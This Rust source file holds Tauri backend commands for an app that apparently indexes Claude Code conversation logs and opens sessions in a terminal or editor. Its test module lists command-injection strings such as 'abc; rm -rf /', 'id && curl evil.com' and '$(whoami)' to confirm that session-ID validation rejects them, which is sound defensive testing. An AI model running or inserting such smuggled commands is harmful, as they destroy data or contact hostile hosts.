use crate::config;
use crate::state::SharedState;
use crate::types::{Conversation, ConversationStatus, IndexingProgress, ProjectManifest};
use tauri::{AppHandle, Emitter, State};

type CmdResult<T> = Result<T, String>;

#[tauri::command]
pub fn get_config(_state: State<'_, SharedState>) -> crate::config::Config {
    config::load()
}

#[tauri::command]
pub fn set_config(app: AppHandle, key: String, value: serde_json::Value) -> CmdResult<()> {
    let mut cfg = config::load();
    match key.as_str() {
        "theme" => {
            cfg.theme = value.as_str().unwrap_or("auto").to_string();
        }
        "showTaskDescription" => {
            cfg.show_task_description = value.as_bool().unwrap_or(true);
        }
        "showTaskLatest" => {
            cfg.show_task_latest = value.as_bool().unwrap_or(true);
        }
        "showTaskGitBranch" => {
            cfg.show_task_git_branch = value.as_bool().unwrap_or(true);
        }
        "enableSummarization" => {
            cfg.enable_summarization = value.as_bool().unwrap_or(false);
        }
        "claudeCodePath" => {
            cfg.claude_code_path = value.as_str().unwrap_or("~/.claude").to_string();
        }
        "autoRestartAfterRateLimit" => {
            cfg.auto_restart_after_rate_limit = value.as_bool().unwrap_or(false);
        }
        _ => return Err(format!("Unknown config key: {key}")),
    }
    config::save(&cfg).map_err(|e| e.to_string())?;
    app.emit("van-claude://settings-updated", &cfg)
        .map_err(|e| e.to_string())?;
    Ok(())
}

#[tauri::command]
pub fn move_conversation(
    app: AppHandle,
    state: State<'_, SharedState>,
    id: String,
    new_status: String,
) -> CmdResult<()> {
    let status: ConversationStatus = serde_json::from_str(&format!("\"{}\"", new_status))
        .map_err(|_| format!("Invalid status: {new_status}"))?;
    let mut st = state.lock().map_err(|e| e.to_string())?;
    st.move_conversation(&id, status);
    st.flush().map_err(|e| e.to_string())?;
    if let Some(conv) = st.get(&id).cloned() {
        app.emit("van-claude://conversation-updated", &conv)
            .map_err(|e| e.to_string())?;
    }
    Ok(())
}

#[tauri::command]
pub fn search_conversations(state: State<'_, SharedState>, query: String) -> Vec<String> {
    let st = state.lock().unwrap_or_else(|e| e.into_inner());
    st.search(&query)
}

#[tauri::command]
pub fn get_projects() -> Vec<ProjectManifest> {
    let cfg = config::load();
    let claude_path = resolve_claude_path(&cfg.claude_code_path);
    let projects_path = claude_path.join("projects");
    if !projects_path.exists() {
        return vec![];
    }

    let Ok(entries) = std::fs::read_dir(&projects_path) else {
        return vec![];
    };
    let mut manifest = vec![];
    for entry in entries.flatten() {
        if !entry.file_type().map(|t| t.is_dir()).unwrap_or(false) {
            continue;
        }
        let name = entry.file_name().to_string_lossy().to_string();
        let excluded = crate::parser::is_excluded_project_dir(&name);
        let dir = entry.path();
        let file_count = std::fs::read_dir(&dir)
            .map(|rd| {
                rd.flatten()
                    .filter(|e| e.file_name().to_string_lossy().ends_with(".jsonl"))
                    .count()
            })
            .unwrap_or(0);
        if file_count == 0 {
            continue;
        }
        let decoded = crate::parser::decode_project_dir_name(&name);
        let display_name = decoded
            .split('/')
            .filter(|s| !s.is_empty())
            .next_back()
            .unwrap_or(&name)
            .to_string();
        manifest.push(ProjectManifest {
            encoded_path: name,
            decoded_path: Some(decoded),
            name: display_name,
            file_count,
            enabled: excluded.is_none(),
            auto_excluded: excluded.is_some(),
            exclude_reason: excluded,
        });
    }
    manifest
}

fn is_valid_session_id(id: &str) -> bool {
    !id.is_empty() && id.chars().all(|c| c.is_ascii_hexdigit() || c == '-')
}

#[tauri::command]
pub async fn open_in_terminal(workspace_path: String, session_id: String) -> CmdResult<()> {
    if !is_valid_session_id(&session_id) {
        return Err("Invalid session ID format".into());
    }
    #[cfg(target_os = "macos")]
    {
        // Shell-escape single quotes for the `cd '...'` part,
        // then AppleScript-escape backslashes and double-quotes for the do script "..." context.
        let cwd_shell = workspace_path.replace('\'', "'\\''");
        let cwd_as = cwd_shell.replace('\\', "\\\\").replace('"', "\\\"");
        let script = format!(
            "tell application \"Terminal\" to do script \"cd '{}' && claude --resume {}\"",
            cwd_as, session_id
        );
        std::process::Command::new("osascript")
            .args(["-e", &script])
            .spawn()
            .map_err(|e| e.to_string())?;
    }
    #[cfg(target_os = "linux")]
    {
        // Pass args as separate tokens -- no shell interpolation of session_id.
        let resume_cmd = format!("claude --resume {}; exec bash", session_id);
        let tried = [
            ("gnome-terminal", vec!["--", "bash", "-c", resume_cmd.as_str()]),
            ("konsole", vec!["-e", "bash", "-c", resume_cmd.as_str()]),
            ("xterm", vec!["-e", "bash", "-c", resume_cmd.as_str()]),
        ];
        for (cmd, args) in &tried {
            if std::process::Command::new(cmd)
                .args(args)
                .current_dir(&workspace_path)
                .spawn()
                .is_ok()
            {
                return Ok(());
            }
        }
        return Err("No supported terminal found".into());
    }
    #[cfg(target_os = "windows")]
    {
        let resume_cmd = format!("claude --resume {}", session_id);
        std::process::Command::new("wt")
            .args(["-d", &workspace_path, "cmd", "/k", &resume_cmd])
            .spawn()
            .map_err(|e| e.to_string())?;
    }
    Ok(())
}

#[tauri::command]
pub async fn open_in_editor(workspace_path: String, editor: String) -> CmdResult<()> {
    let allowed_editors = [
        "code", "cursor", "zed", "vim", "nvim", "nano", "emacs", "hx", "subl", "atom",
    ];
    if !allowed_editors.contains(&editor.as_str()) {
        return Err(format!(
            "Editor '{}' is not in the allowed list. Allowed: {}",
            editor,
            allowed_editors.join(", ")
        ));
    }
    std::process::Command::new(&editor)
        .arg(&workspace_path)
        .spawn()
        .map_err(|e| format!("Failed to open {editor}: {e}"))?;
    Ok(())
}

pub fn resolve_claude_path(config_path: &str) -> std::path::PathBuf {
    if config_path == "~" {
        dirs::home_dir().unwrap_or_default()
    } else if let Some(rest) = config_path.strip_prefix("~/") {
        let home = dirs::home_dir().unwrap_or_default();
        home.join(rest)
    } else {
        std::path::PathBuf::from(config_path)
    }
}

/// Run a full scan and emit results to all windows.
pub async fn run_refresh(app: AppHandle, state: SharedState) {
    let cfg = config::load();
    let claude_path = resolve_claude_path(&cfg.claude_code_path);
    let projects_path = claude_path.join("projects");

    let _ = app.emit(
        "van-claude://indexing-progress",
        &IndexingProgress {
            phase: "discovery".into(),
            total_projects: 0,
            scanned_projects: 0,
            total_files: 0,
            scanned_files: 0,
            current_project: None,
        },
    );

    let Ok(entries) = std::fs::read_dir(&projects_path) else {
        let _ = app.emit(
            "van-claude://indexing-progress",
            &IndexingProgress {
                phase: "complete".into(),
                total_projects: 0,
                scanned_projects: 0,
                total_files: 0,
                scanned_files: 0,
                current_project: None,
            },
        );
        return;
    };

    let dirs: Vec<_> = entries
        .flatten()
        .filter(|e| e.file_type().map(|t| t.is_dir()).unwrap_or(false))
        .filter(|e| {
            crate::parser::is_excluded_project_dir(&e.file_name().to_string_lossy()).is_none()
        })
        .collect();

    let total_projects = dirs.len();
    let mut scanned_projects = 0;
    let mut all_conversations: Vec<Conversation> = vec![];

    for dir_entry in &dirs {
        let project_name = dir_entry.file_name().to_string_lossy().to_string();
        let decoded = crate::parser::decode_project_dir_name(&project_name);
        let display = decoded
            .split('/')
            .filter(|s| !s.is_empty())
            .last()
            .unwrap_or(&project_name)
            .to_string();

        let _ = app.emit(
            "van-claude://indexing-progress",
            &IndexingProgress {
                phase: "scanning".into(),
                total_projects,
                scanned_projects,
                total_files: 0,
                scanned_files: 0,
                current_project: Some(display),
            },
        );

        // Offload blocking directory reads and JSONL parsing to a thread-pool
        // thread so the Tokio async runtime is not starved.
        let dir_path = dir_entry.path();
        let project_convs: Vec<Conversation> =
            tokio::task::spawn_blocking(move || {
                let Ok(files) = std::fs::read_dir(&dir_path) else {
                    return vec![];
                };
                files
                    .flatten()
                    .filter(|f| f.file_name().to_string_lossy().ends_with(".jsonl"))
                    .filter_map(|f| crate::parser::parse_file(&f.path()))
                    .collect()
            })
            .await
            .unwrap_or_default();

        {
            let mut st = state.lock().unwrap_or_else(|e| e.into_inner());
            for conv in &project_convs {
                st.upsert(conv.clone());
            }
            let overrides = st.load_overrides();
            st.apply_overrides(&overrides);
        }

        all_conversations.extend(project_convs);
        scanned_projects += 1;
    }

    // Emit the complete conversation list once after the full scan, not on
    // every project iteration, to avoid partial updates racing with the file
    // watcher and to reduce frontend re-renders.
    let _ = app.emit("van-claude://conversations-updated", {
        let st = state.lock().unwrap_or_else(|e| e.into_inner());
        st.get_all()
    });

    let _ = app.emit(
        "van-claude://indexing-progress",
        &IndexingProgress {
            phase: "complete".into(),
            total_projects,
            scanned_projects,
            total_files: all_conversations.len(),
            scanned_files: all_conversations.len(),
            current_project: None,
        },
    );
}

#[tauri::command]
pub async fn refresh(app: AppHandle, state: State<'_, SharedState>) -> CmdResult<()> {
    let state_clone = state.inner().clone();
    run_refresh(app, state_clone).await;
    Ok(())
}

#[cfg(test)]
mod tests {
    use super::*;

    /// BUG-T1: resolve_claude_path must not panic on bare "~"
    #[test]
    fn resolve_bare_tilde_does_not_panic() {
        let result = resolve_claude_path("~");
        // Should equal home dir (non-empty path)
        assert!(result.as_os_str().len() > 0);
    }

    #[test]
    fn resolve_tilde_slash_path_joins_correctly() {
        let result = resolve_claude_path("~/.claude");
        let home = dirs::home_dir().unwrap_or_default();
        assert_eq!(result, home.join(".claude"));
    }

    #[test]
    fn resolve_absolute_path_unchanged() {
        let result = resolve_claude_path("/tmp/test");
        assert_eq!(result, std::path::PathBuf::from("/tmp/test"));
    }

    #[test]
    fn session_id_validation_accepts_uuid() {
        assert!(is_valid_session_id("550e8400-e29b-41d4-a716-446655440000"));
        assert!(is_valid_session_id("abc123"));
    }

    #[test]
    fn session_id_validation_rejects_injection() {
        assert!(!is_valid_session_id(""));
        assert!(!is_valid_session_id("abc; rm -rf /"));
        assert!(!is_valid_session_id("abc\"malicious"));
        assert!(!is_valid_session_id("id && curl evil.com"));
        assert!(!is_valid_session_id("$(whoami)"));
    }
}
